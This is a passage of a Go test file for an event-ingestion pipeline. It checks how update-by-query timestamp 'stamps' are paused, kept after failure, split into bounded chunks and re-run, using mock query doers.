	rd := &recDoer{done: make(chan struct{}, 4)}
	p := &Pipeline{Store: fb, ByQuery: rd, Prefix: "sig", Now: func() time.Time { return clock }}
	p.stampMu.Lock()
	p.stampHeld = time.Now().Add(300 * time.Millisecond)
	p.stampMu.Unlock()
	if _, err := p.IngestEvents(context.Background(), []Event{{Time: clock, Model: "Other", Fields: map[string]any{"message": "x"}}}); err != nil {
		t.Fatal(err)
	}
	select {
	case <-rd.done:
		t.Fatal("stamped during the pause")
	case <-time.After(100 * time.Millisecond):
	}
	select {
	case <-rd.done:
	case <-time.After(5 * time.Second):
		t.Fatal("the stamp was dropped, not kept for after the pause")
	}
}

func TestFailedStampIsKept(t *testing.T) {
	at := time.Date(2026, 3, 1, 10, 0, 0, 0, time.UTC)
	m := mergeStamp(nil, "i", &stampSet{from: at, to: at, n: 1, ids: []string{"a"}, senders: map[string]bool{"x=1": true}})
	m = mergeStamp(m, "i", &stampSet{from: at.Add(time.Minute), to: at.Add(time.Minute), n: 2, noID: true, senders: map[string]bool{"x=2": true}})
	got := m["i"]
	if got.n != 3 || !got.noID || got.ids != nil || !got.to.Equal(at.Add(time.Minute)) || len(got.senders) != 2 {
		t.Errorf("merged %+v", got)
	}
	fail := &failDoer{}
	p := &Pipeline{ByQuery: fail, Now: time.Now}
	p.stampSlow([]store.IndexedDoc{{Index: "sig-other-2026.03.01", ID: "a", Doc: map[string]any{"@timestamp": at.Format(time.RFC3339Nano)}}})
	deadline := time.Now().Add(5 * time.Second)
	for {
		p.stampMu.Lock()
		kept, held := len(p.stamps), p.stampHeld.After(time.Now())
		p.stampMu.Unlock()
		if kept == 1 && held {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("after a failed stamp: kept %d, paused %v", kept, held)
		}
		time.Sleep(10 * time.Millisecond)
	}
}

// A large stamp runs in chunks, each with the time it starts, so none
// runs long with an old time; it stops once a chunk finds fewer than it
// may stamp (round 4 re-check, 3).
func TestLargeStampRunsInChunks(t *testing.T) {
	clock := time.Date(2026, 3, 1, 10, 0, 0, 0, time.UTC)
	cd := &chunkDoer{totals: []int{stampChunk, stampChunk, 7}}
	p := &Pipeline{ByQuery: cd, Now: func() time.Time { clock = clock.Add(time.Minute); return clock }}
	set := &stampSet{from: clock, to: clock, n: 3 * stampChunk, noID: true, noOrigin: true}
	if err := p.stampChunks("i", set); err != nil {
		t.Fatal(err)
	}
	if len(cd.bodies) != 3 {
		t.Fatalf("%d chunks, want 3", len(cd.bodies))
	}
	seen := map[string]bool{}
	for _, b := range cd.bodies {
		if !strings.Contains(b, fmt.Sprintf(`"max_docs":%d`, stampChunk)) {
			t.Errorf("chunk not bounded: %s", b)
		}
		at := regexp.MustCompile(`"at":"([^"]+)"`).FindStringSubmatch(b)
		if at == nil || seen[at[1]] {
			t.Errorf("chunk without a time of its own: %s", b)
		} else {
			seen[at[1]] = true
		}
	}
	// A chunk that fails: the next try stamps again what it stamped.
	cd = &chunkDoer{totals: []int{stampChunk}, failAt: 1}
	p.ByQuery = cd
	set = &stampSet{from: clock, to: clock, n: stampChunk, noID: true, noOrigin: true}
	if err := p.stampChunks("i", set); err == nil || set.restamp.IsZero() {
		t.Fatalf("err %v, restamp %v", err, set.restamp)
	}
	b, _ := json.Marshal(stampBody(set, stampChunk, clock))
	if !strings.Contains(string(b), `"range":{"`+StoredField+`":{"lte":"`+FormatStored(set.restamp)+`"}}`) {
		t.Errorf("does not stamp again: %s", b)
	}
}

// chunkDoer answers stamps with totals in turn, and fails the failAt-th
// (from 0) when failAt > 0.
type chunkDoer struct {
	totals []int
	failAt int
	bodies []string
}

func (c *chunkDoer) Do(_ context.Context, _, _ string, body any, out any) error {
	b, _ := json.Marshal(body)
	c.bodies = append(c.bodies, string(b))
	i := len(c.bodies) - 1
	if c.failAt > 0 && i == c.failAt {
		return errors.New("timed out")
	}
	n := 0
	if i < len(c.totals) {
		n = c.totals[i]
	}
	return json.Unmarshal([]byte(fmt.Sprintf(`{"total":%d}`, n)), out)
}

type failDoer struct{}

func (failDoer) Do(context.Context, string, string, any, any) error { return errors.New("busy") }
